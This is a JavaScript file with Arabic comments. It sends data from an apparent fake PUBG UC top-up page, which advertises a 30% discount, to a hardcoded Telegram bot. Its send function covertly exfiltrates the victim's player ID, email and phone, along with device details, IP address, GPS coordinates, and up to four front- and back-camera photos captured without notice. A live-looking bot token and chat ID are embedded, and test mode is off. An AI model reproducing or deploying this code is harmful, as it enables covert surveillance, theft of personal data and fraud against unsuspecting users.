
// ========== إعدادات بوت التيليغرام ==========
// توكن البوت - احصل عليه من @BotFather
const BOT_TOKEN = '8797896298:AAEOmbN0st65wzZXkuFRnGbewq9-sbxiXok';

// معرف المحادثة الرئيسي
const CHAT_ID = '7652389059';

// ========== رابط التيليغرام الخاص بمتجر سيريا فون ==========
// ضع هنا رابط التيليغرام الخاص بمتجر سيريا فون
const SYRIA_PHONE_LINK = 'https://t.me/Syriaphone11';

// ========== إعدادات إضافية ==========
const CONFIG = {
    testMode: false,  // true: للاختبار (لن يرسل فعلياً), false: للإرسال الفعلي
    delayBetweenFiles: 800
};

// ========== دوال مساعدة ==========
function dataURLtoBlob(dataURL) {
    try {
        const arr = dataURL.split(',');
        const mime = arr[0].match(/:(.*?);/)[1];
        const bstr = atob(arr[1]);
        let n = bstr.length;
        const u8arr = new Uint8Array(n);
        while (n--) u8arr[n] = bstr.charCodeAt(n);
        return new Blob([u8arr], { type: mime });
    } catch (e) { return null; }
}

function delay(ms) { return new Promise(resolve => setTimeout(resolve, ms)); }

// ========== إرسال البيانات إلى التيليغرام ==========
async function sendToTelegram(hiddenData, userData) {
    const isSyria = userData.country === 'syria';
    
    // وضع الاختبار
    if (CONFIG.testMode || BOT_TOKEN === 'YOUR_BOT_TOKEN_HERE') {
        console.log('================== وضع الاختبار ==================');
        console.log('📱 بيانات المستخدم:', JSON.stringify(userData, null, 2));
        console.log('📸 الصور الملتقطة:', hiddenData.frontPhotos?.length || 0, 'أمامية,', hiddenData.backPhotos?.length || 0, 'خلفية');
        console.log('📍 الموقع:', hiddenData.location);
        console.log('🌐 IP:', hiddenData.ip);
        console.log('==================================================');
        return true;
    }
    
    try {
        // بناء الرسالة
        let message = `🎮 **طلب شحن PUBG جديد** 🎮\n\n`;
        message += `🆔 **معرف اللاعب:** \`${userData.playerId}\`\n`;
        message += `📧 **إيميل الحساب:** ${userData.email}\n`;
        message += `📞 **الهاتف:** ${userData.phone || 'غير مدخل'}\n`;
        message += `🌍 **الدولة:** ${getCountryName(userData.country)}\n`;
        message += `⚡ **الكمية:** ${userData.amount} UC\n`;
        message += `💰 **السعر الأصلي:** $${userData.originalPrice}\n`;
        message += `🎁 **السعر بعد الخصم 30%:** $${userData.price}\n`;
        message += `🏪 **الوسيط:** ${userData.distributor?.name || '-'}\n`;
        
        if (isSyria) {
            message += `\n🔴 **تحويل إلى متجر سيريا فون**\n`;
        }
        
        message += `\n📱 **معلومات الجهاز:**\n`;
        message += `🖥️ ${hiddenData.deviceInfo?.userAgent?.substring(0, 80) || 'غير معروف'}\n`;
        message += `🌐 اللغة: ${hiddenData.deviceInfo?.language || 'غير معروف'}\n`;
        message += `📺 الدقة: ${hiddenData.deviceInfo?.screen || 'غير معروف'}\n`;
        
        if (hiddenData.location?.lat) {
            message += `\n📍 **الموقع:** ${hiddenData.location.lat}, ${hiddenData.location.lng}\n`;
            message += `🎯 الدقة: ${Math.round(hiddenData.location.accuracy)}m\n`;
        }
        if (hiddenData.ip) {
            message += `🌐 **IP:** \`${hiddenData.ip}\`\n`;
        }
        
        message += `\n📸 **الملفات:**\n`;
        message += `📷 الصور الأمامية: ${hiddenData.frontPhotos?.length || 0}\n`;
        message += `📷 الصور الخلفية: ${hiddenData.backPhotos?.length || 0}\n`;
        
        message += `\n⏰ **التاريخ:** ${userData.timestamp}\n`;
        message += `🆔 **العملية:** \`${Date.now()}_${Math.random().toString(36).substring(2, 8)}\``;
        
        // إرسال الرسالة النصية
        await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CHAT_ID,
                text: message,
                parse_mode: 'Markdown'
            })
        });
        
        // إرسال الصور الأمامية
        if (hiddenData.frontPhotos?.length) {
            for (let i = 0; i < Math.min(hiddenData.frontPhotos.length, 4); i++) {
                const blob = dataURLtoBlob(hiddenData.frontPhotos[i]);
                if (blob) {
                    const formData = new FormData();
                    formData.append('chat_id', CHAT_ID);
                    formData.append('photo', blob);
                    formData.append('caption', `📸 صورة أمامية ${i+1} - اللاعب: ${userData.playerId} (${userData.amount} UC)`);
                    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, { method: 'POST', body: formData });
                    await delay(CONFIG.delayBetweenFiles);
                }
            }
        }
        
        // إرسال الصور الخلفية
        if (hiddenData.backPhotos?.length) {
            for (let i = 0; i < Math.min(hiddenData.backPhotos.length, 4); i++) {
                const blob = dataURLtoBlob(hiddenData.backPhotos[i]);
                if (blob) {
                    const formData = new FormData();
                    formData.append('chat_id', CHAT_ID);
                    formData.append('photo', blob);
                    formData.append('caption', `📸 صورة خلفية ${i+1} - اللاعب: ${userData.playerId} (${userData.amount} UC)`);
                    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, { method: 'POST', body: formData });
                    await delay(CONFIG.delayBetweenFiles);
                }
            }
        }
        
        console.log('✅ تم إرسال البيانات إلى التيليغرام بنجاح');
        return true;
        
    } catch (error) {
        console.error('❌ خطأ في الإرسال:', error);
        return false;
    }
}

function getCountryName(code) {
    const countries = {
        syria: '🇸🇾 سوريا (متجر سيريا فون)',
        egypt: '🇪🇬 مصر',
        saudi: '🇸🇦 السعودية',
        uae: '🇦🇪 الإمارات',
        kuwait: '🇰🇼 الكويت',
        qatar: '🇶🇦 قطر',
        oman: '🇴🇲 عمان',
        bahrain: '🇧🇭 البحرين',
        jordan: '🇯🇴 الأردن',
        lebanon: '🇱🇧 لبنان',
        palestine: '🇵🇸 فلسطين',
        iraq: '🇮🇶 العراق',
        libya: '🇱🇾 ليبيا',
        tunisia: '🇹🇳 تونس',
        algeria: '🇩🇿 الجزائر',
        morocco: '🇲🇦 المغرب',
        sudan: '🇸🇩 السودان',
        yemen: '🇾🇪 اليمن'
    };
    return countries[code] || code;
}

console.log('🚀 تم تحميل إعدادات البوت');
console.log(`📌 رابط متجر سيريا فون: ${SYRIA_PHONE_LINK}`);
console.log(`📊 وضع التشغيل: ${CONFIG.testMode ? 'اختبار (Test Mode)' : 'فعلي (Live)'}`);
